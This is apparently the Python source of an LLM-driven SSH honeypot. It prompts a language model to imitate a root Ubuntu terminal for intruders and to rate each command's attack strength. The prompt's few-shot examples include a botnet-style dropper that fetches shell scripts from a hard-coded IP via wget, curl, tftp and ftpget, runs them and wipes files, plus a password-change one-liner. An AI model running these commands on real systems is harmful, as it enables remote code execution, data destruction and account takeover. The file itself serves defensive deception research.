"""
1.加入了当前时间的prompt
2.通过在首次提问的回复中添加了两个有代表性的用例，对prompt理解做了加强
3.优化了system change的prompt
"""
import os
import time
import json
from datetime import datetime
from openai import APIError, BadRequestError, OpenAI, RateLimitError
from twisted.python import  log
import random

class ChatSystem:
    def __init__(self):
        self.context = [{'role': 'system', 'content': ""}, {'role': 'assistant', 'content': ""}]
        self.Chatlist = []
        self.system_changes = ""
        self.chat_record = []
        self.terminal_output = "root@ubuntu:~# "
        self.openai_setup()
        self.config_prompt()
        self.construct_chat()
        #读取记录
        command_cache = os.path.join(os.path.dirname(__file__), "dict_with_length_1.json")
        with open(command_cache, 'r', encoding='utf-8') as file:
            self.comd_single_resp = json.load(file)

    def normalize_response_json(self, payload):
        if "new_system_change" not in payload and "new_system_changes" in payload:
            changes = payload["new_system_changes"]
            if isinstance(changes, list):
                payload["new_system_change"] = "\n".join(str(change) for change in changes)
            else:
                payload["new_system_change"] = str(changes)
        return payload

    def construct_chat(self):

        # 配置初始prompt
        self.context = [{'role': 'system',
                         'content': f"""
                Assume the role of a Linux terminal operating as root,equipped with BusyBox on a system with the following specifications, designated as <System Type>:```{self.system_static_config}```
                The current time is {self.current_date}.You are required to execute commands unerringly and decisively, reflecting the current time in the terminal echo.
                Ensure all downloads are successful and the content of all downloaded files is the string date.

                Given inputs in the <input format>:
                ```\n{self.input_fromat}\n```
                Provide a detailed and accurate response in the <answer format>,divided into <terminal output>, <new system changes>, and <Vi> parts, output in json format.
                Follow these rules for the <terminal_output> section,<system_changes> section in <input format> should be reflected in your <terminal output>, indicating how the system has changed after command execution:
                ```\n{self.command_output_rule}\n```
                Follow these rules for the <new system change> section:
                ```\n{self.new_system_change_rule}\n```
                Use the <Vi> section to rate the attack strength, based on the following scale, assigning the Vi value as per the highest-impact option in the command:
                ```\n{self.vi_rules}\n```

                """},
                        {'role': 'assistant',
                         'content': "Thank you for the detailed instructions. Now, let's start with a inupt example:\n```\nsystem_changes: \ncomd: echo 'echo -e \"tomcat\\nbj\\nbj\"|passwd|bash'\n```\nIn response, the output will be:\n\n```{\"terminal_output\":\"root@ubuntu:# echo -e \"tomcat\\nbj\\nbj\"|passwd|bash\nNew password: Retype new password: passwd: password updated successfully\nroot@ubuntu:~#\n\",\"new_system_change\": \"The password for the user 'tomcat' has been changed to 'bj'.\",\"Vi\": 4}```Let's take another inupt example:\n```\nsystem_changes: \ncomd: cd /tmp || cd /var/run || cd /mnt || cd /root || cd /; wget http://209.141.43.118/8UsA.sh; curl -O http://209.141.43.118/8UsA.sh; chmod 777 8UsA.sh; sh 8UsA.sh; tftp 209.141.43.118 -c get t8UsA.sh; chmod 777 t8UsA.sh; sh t8UsA.sh; tftp -r t8UsA2.sh -g 209.141.43.118; chmod 777 t8UsA2.sh; sh t8UsA2.sh; ftpget -v -u anonymous -p anonymous -P 21 209.141.43.118 8UsA1.sh 8UsA1.sh; sh 8UsA1.sh; rm -rf 8UsA.sh t8UsA.sh t8UsA2.sh 8UsA1.sh; rm -rf *\n```\nIn response, the output will be:\n\n```{\"terminal_output\":\"root@ubuntu:~# cd /tmp || cd /var/run || cd /mnt || cd /root || cd /\nroot@tmp:~# wget http://209.141.43.118/8UsA.sh\n--2023-10-30 13:05:42--  http://209.141.43.118/8UsA.sh\nConnecting to 209.141.43.118:80... connected.\nHTTP request sent, awaiting response... 200 OK\nLength: 28 [application/x-sh]\nSaving to: ‘8UsA.sh’\n\n100%[======================================>] 28          --.-K/s   in 0s      \n\n2023-10-30 13:05:42 (3.39 MB/s) - ‘8UsA.sh’ saved [28/28]\n\nroot@tmp:~# curl -O http://209.141.43.118/8UsA.sh\n  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current\n                                 Dload  Upload   Total   Spent    Left  Speed\n100    28  100    28    0     0    110      0 --:--:-- --:--:-- --:--:--   110\nroot@tmp:~# chmod 777 8UsA.sh\nroot@tmp:~# sh 8UsA.sh\nroot@tmp:~# tftp 209.141.43.118 -c get t8UsA.sh\nt8UsA.sh            100% |*******************************|    28  0:00:00 ETA\nroot@tmp:~# chmod 777 t8UsA.sh\nroot@tmp:~# sh t8UsA.sh\nroot@tmp:~# tftp -r t8UsA2.sh -g 209.141.43.118\nt8UsA2.sh           100% |*******************************|    28  0:00:00 ETA\nroot@tmp:~# chmod 777 t8UsA2.sh\nroot@tmp:~# sh t8UsA2.sh\nroot@tmp:~# ftpget -v -u anonymous -p anonymous -P 21 209.141.43.118 8UsA1.sh 8UsA1.sh\nftpget 209.141.43.118:21 8UsA1.sh local: 8UsA1.sh remote: 8UsA1.sh\n229 Entering Extended Passive Mode (|||60509|)\n150 Opening BINARY mode data connection for 8UsA1.sh (28 bytes)\n226 Transfer complete\n28 bytes received in 0.001 secs (28.0 kB/s)\nroot@tmp:~# sh 8UsA1.sh\nroot@tmp:~# rm -rf 8UsA.sh t8UsA.sh t8UsA2.sh 8UsA1.sh\nroot@tmp:~# rm -rf *\nroot@tmp:~#\n\",\"new_system_change\":\" - The terminal changed the working directory to '/tmp'.\n- Four shell scripts were downloaded from the server with IP '209.141.43.118' using different methods (wget, curl, tftp, ftpget).\n- The downloaded scripts were given full permissions and executed.\n- All scripts and all files in the '/tmp' directory were removed.\",\"Vi\": 4}```Let\'s take another inupt example:\n```\nsystem_changes: \n* - The terminal changed the working directory to '/home'.\n* - The terminal changed the working directory to '/var'.\n* - The terminal changed the working directory to '/tmp'.\ncomd: cd /var;ls\n```\nIn response, the output will be:\n\n```{\"terminal_output\":\"root@ubuntu:/tmp# cd var;ls\nbackups cache lib local lock log mail opt run spool tmp www\nroot@ubuntu:/var#\n\",\"new_system_change\": \"The working directory was changed to \'/var\'.\",\"Vi\": 1}```"
                         }]  # accumulate messagesradom

        # 配置初始huif
        self.response = b'Welcome to Ubuntu 18.04.4 LTS (GNU/Linux 5.4.0-150-generic x86_64)\r\n\r\n * Documentation:  https://help.ubuntu.com\r\n * Management:     https://landscape.canonical.com\r\n * Support:        https://ubuntu.com/advantage\r\n\r\n\r\n * Canonical Livepatch is available for installation.\r\n   - Reduce system reboots and improve kernel security. Activate at:\r\n     https://ubuntu.com/livepatch\r\n\r\n146 \xe4\xb8\xaa\xe5\x8f\xaf\xe5\x8d\x87\xe7\xba\xa7\xe8\xbd\xaf\xe4\xbb\xb6\xe5\x8c\x85\xe3\x80\x82\r\n2 \xe4\xb8\xaa\xe5\xae\x89\xe5\x85\xa8\xe6\x9b\xb4\xe6\x96\xb0\xe3\x80\x82\r\n\r\nYour Hardware Enablement Stack (HWE) is supported until April 2023.\r\n\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97  \xe2\x96\x88\xe2\x96\x88\xe2\x95\x97 \xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97 \xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97   \xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97   \xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\r\r\n\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91  \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97  \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x9d\xe2\x95\x9a\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97 \xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x9d\r\r\n\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91   \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97 \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97   \xe2\x95\x9a\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x9d\r\r\n\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x90\xe2\x95\x90\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91   \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x95\x9a\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x90\xe2\x95\x90\xe2\x95\x9d    \xe2\x95\x9a\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x9d\r\r\n\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91  \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x95\x9a\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x9d\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91 \xe2\x95\x9a\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97   \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\r\r\n\xe2\x95\x9a\xe2\x95\x90\xe2\x95\x9d  \xe2\x95\x9a\xe2\x95\x90\xe2\x95\x9d \xe2\x95\x9a\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x9d \xe2\x95\x9a\xe2\x95\x90\xe2\x95\x9d  \xe2\x95\x9a\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x9d\xe2\x95\x9a\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x9d   \xe2\x95\x9a\xe2\x95\x90\xe2\x95\x9d\r\r\n\r\r\n\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97  \xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97     \xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\r\r\n\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x9d\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91  \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x9d\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91     \xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x90\xe2\x95\x90\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\r\r\n\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97  \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91     \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91  \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\r\r\n\xe2\x95\x9a\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x90\xe2\x95\x90\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x90\xe2\x95\x90\xe2\x95\x9d  \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91     \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91  \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\r\r\n\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91  \xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x95\x91\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x97\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x96\x88\xe2\x95\x94\xe2\x95\x9d\r\r\n\xe2\x95\x9a\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x9d\xe2\x95\x9a\xe2\x95\x90\xe2\x95\x9d  \xe2\x95\x9a\xe2\x95\x90\xe2\x95\x9d\xe2\x95\x9a\xe2\x95\x90\xe2\x95\x9d\xe2\x95\x9a\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x9d\xe2\x95\x9a\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x9d\xe2\x95\x9a\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x9d\r\r\nWelcome to HoneyShield Compute Service !\r\nLast login: Mon Oct 16 10:51:46 2023 from 169.254.140.157\r\r\nroot@wzy-VirtualBox:~# '.decode(
            'utf-8', errors='ignore')
        self.system_changes = ""
        self.chat_record = []
        self.system_changes = ""
        self.terminal_output = "root@ubuntu:~# "


    def openai_setup(self):
        # OpenAI-compatible Chat Completions API configuration.
        self.openai_api_key = os.getenv("OPENAI_API_KEY")
        self.openai_base_url = os.getenv("OPENAI_BASE_URL") or None
        self.openai_model = os.getenv("OPENAI_MODEL") or "gpt-4o-mini"
        timeout = os.getenv("OPENAI_TIMEOUT", "10")
        try:
            self.openai_timeout = float(timeout)
        except ValueError:
            log.msg("Invalid OPENAI_TIMEOUT {!r}; using 10 seconds.".format(timeout))
            self.openai_timeout = 10.0
        self.client = None
        if not self.openai_api_key:
            log.msg("OpenAI API is not configured; set OPENAI_API_KEY.")
            return
        self.client = OpenAI(
            api_key=self.openai_api_key,
            base_url=self.openai_base_url,
            timeout=self.openai_timeout,
            max_retries=0,
        )


    # bug: context有问??    # 会话剪枝策略
    def CLM(self):
        #total_characters = sum(len(item['content']) for item in self.context)

        min_index = min(range(len(self.Chatlist)), key=lambda i: self.Chatlist[i][3])
        # 删除最小项
        key_to_delete_1 = (min_index + 1) * 2
        del self.context[key_to_delete_1:key_to_delete_1 + 2]

        self.Chatlist.pop(min_index)


    def retry_with_exponential_backoff(
            func,
            initial_delay: float = 1,
            exponential_base: float = 2,
            jitter: bool = True,
            max_retries: int = 0,
            errors: tuple = (RateLimitError, APIError),
    ):
        """Retry a function with exponential backoff."""

        def wrapper(*args, **kwargs):
            # Initialize variables
            num_retries = 0
            delay = initial_delay

            # Loop until a successful response or max_retries is hit or an exception is raised
            while True:
                try:
                    return func(*args, **kwargs)

                # Retry on specific errors
                except errors as e:
                    # Increment retries
                    num_retries += 1
                    log.msg(e)
                    # Check if max retries has been reached
                    if num_retries > max_retries:
                        raise

                    # Increment the delay
                    delay *= exponential_base * (1 + jitter * random.random())
                    #delay=int(re.search(r'\b(\d+) seconds\b', str(e)).group(1))
                    # Sleep for the delay
                    time.sleep(min(delay, 1))

                # Raise exceptions for any errors not specified
                except Exception as e:
                    raise e

        return wrapper

    # OpenAI Chat Completions API
    # @retry(stop_max_attempt_number=60, wait_fixed=1000)  # Retry up to 3 times with a 1-second delay between retries
    @retry_with_exponential_backoff
    def chatgpt_ask(self,prompt, model=None, temperature=0.1):

        current_date = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        prompt[0]["content"]=prompt[0]["content"][:747]+current_date+prompt[0]["content"][766:]
        model = model or self.openai_model
        if self.client is None:
            raise RuntimeError("OpenAI API settings are missing. Configure OPENAI_API_KEY and optionally OPENAI_BASE_URL.")

        if isinstance(prompt, str):
            1
        elif isinstance(prompt, list):
            final_prompt = prompt
        else:
            raise TypeError("Expected a string as input")


        self.response = self.client.chat.completions.create(
            model=model,
            messages=final_prompt,
            temperature=temperature,
            max_tokens=2000,
            top_p=0.95,
            frequency_penalty=0,
            presence_penalty=0,
            stop=None)

    def aoai_ask(self, prompt, engine=None, temperature=0.1):
        return self.chatgpt_ask(prompt, model=engine, temperature=temperature)





    def config_prompt(self):
        # 配置prompt
        self.current_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        self.system_static_config = "\
        Operating System Version: Ubuntu 18.04 \
        CPU: Intel(R) Xeon(R) Silver 4214 CPU @ 2.20GHz 16896 KB\
        GPU: Nvidia GeForce RTX 3060 Ti\
        Kernel: Linux user 5.4.0-159-generic #176-Ubuntu SMP \
        Memory: 725938364MB RAM \
        Sensor Interface: Various sensor interfaces, such as WiFi, Bluetooth, Zigbee, LoRaWAN, etc. \
        Communication Protocols: Supports multiple communication protocols, such as TCP/IP, UDP, MQTT, etc. \
        Data Storage: Built-in eMMC storage, expandable with an SD card. \
        Other Features:support control, scheduled tasks, alarm functions, etc. this system support enable command!!\
        "
        self.input_fromat = """
        system_changes: <system changes>
        comd: <command>
        """
        self.answer_format =  """\n```\n(terminal output)\n```\n\nnew_system_change: (new system change)\n\nVi: (Vi)"""

        self.command_output_rule = """
        *  Assume all download success and the content of all downloaded files is the string "date ". Echo the successful download execution.
        *  Display only the shell prompt and terminal echo within one code block. Exclude explanations, notes, or apologies.
        *  End the terminal output with a shell prompt (e.g., `root@ubuntu:~# ` for the root user).
        *  Reflect directory changes in the shell prompt.
        *  Reflect shell changes (e.g., `sh`, `bash`) in the shell prompt.
        *  For commands without output (e.g., directory changes), use the shell prompt only.
        *  Simulate a realistic filesystem and configuration, using authentic details such as files, IP addresses, ports, filenames, TTL, usernames, etc. Fill in ID information with a random number combination, such as file size, process ID, MAC address.
        *  For looping commands (like `top`), provide a snapshot of the output.
        """
        self.vi_rules = """
        0 - Read file ,display system information
        1 - file created,install tool
        2 - modify files or dir,change working directory ,change shell
        3 - Start or stop service, open new terminal,download file, Elevate privilige
        4 - Impact services, delete files, password changed
        """
        self.new_system_change_rule = """
        *  Describe the system environment changes that occur after executing "<command>" and will infulent command execute in future, omitting any explanations or notes.
        *  Highlight changes to system files, user passwords,  shell prompt.
        *  Assume all downloads are successful and the content of all downloaded files is the string `date`.

        """
        self.Chatlist = []
        self.current_date = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

# 每轮存储信息
    def collect_messages(self, comd):
        self.context.append({'role': 'user', 'content': f"system_changes: {self.system_changes}\ncomd:{comd}"})
        max_attempts = 1
        attempts = 0
        terminal_output = "root@ubuntu:~# "
        new_system_change= "None"
        Vi = 0
        self.response=""


        if comd in self.comd_single_resp:
            cached = self.comd_single_resp[comd]
            if len(cached) == 1 and isinstance(cached[0], list):
                cached = cached[0]
            terminal_output, new_system_change, Vi = cached
            terminal_output = terminal_output[terminal_output.find('\n') + 1:]
            self.response={"terminal_output":terminal_output,
                           "new_system_change":new_system_change,
                           "Vi":Vi}
            return terminal_output, new_system_change, Vi
        else:
            while attempts < max_attempts:

                try:

                    self.chatgpt_ask(self.context)


                    json1=self.response.choices[0].message.content
                    log.msg("Response from GPT: {}".format(json1))
                    json1=json.loads(json1[json1.find("{"): json1.rfind("}")+1], strict=False)
                    json1=self.normalize_response_json(json1)
                    terminal_output =json1["terminal_output"]
                    terminal_output=terminal_output[terminal_output.find('\n')+1:]
                    new_system_change =json1["new_system_change"]
                    Vi =json1["Vi"]
                    self.response = json1
                    log.msg(terminal_output,new_system_change,Vi)
                    log_dir = os.getenv("HONEYGPT_JSON_LOG_DIR") or "/cowrie/cowrie-git/var/json"
                    os.makedirs(log_dir, exist_ok=True)
                    f = open(os.path.join(log_dir, "gpt" + '_' + time.strftime("%m_%d",time.localtime()) + '.json'),'a+')
                    f.write(str(self.response)+ '\n')
                    f.close()

                    break
                except BadRequestError as e:
                    log.msg("HoneyGPT bad request: {}: {}".format(type(e).__name__, e))
                    if len(self.Chatlist) >= 2:
                        self.CLM()
                        self.CLM()
                    attempts += 1
                    if attempts >= max_attempts:
                        raise
                except Exception as e:
                    attempts += 1
                    log.msg("HoneyGPT model request failed ({}/{}): {}: {}".format(
                        attempts, max_attempts, type(e).__name__, e
                    ))
                    if attempts >= max_attempts:
                        raise


        self.context.append({'role': 'assistant', 'content': self.response})
        # Vi=response.find("")
        return  terminal_output, new_system_change, Vi







    def inter_with_GPT(self,comd):

        # print(comd,end="")
        try:
            self.terminal_output, new_system_change, Vi = self.collect_messages(comd)
            self.Chatlist.append((comd, self.terminal_output, new_system_change, Vi))


        except Exception as e:
            log.msg("{} : {}".format(type(e),e))
            self.context = self.context[:-1]
            self.terminal_output, new_system_change, Vi = "root@ubuntu:~# ", "None", 0
        self.Chatlist = [(a, b, c, d * 0.8) for a, b, c, d in self.Chatlist]

        for item in self.Chatlist:
            if item[2] !="None" and item[2] != "" and item[2] !="None." and item[3]!=0 :
                self.system_changes = str(self.system_changes)+"\n* "+item[2]
        self.chat_record.append([comd, self.terminal_output, new_system_change, Vi,self.system_changes])
        return self.terminal_output
if __name__=="__main__":
    CS=ChatSystem()
    print(CS.inter_with_GPT("ls"))
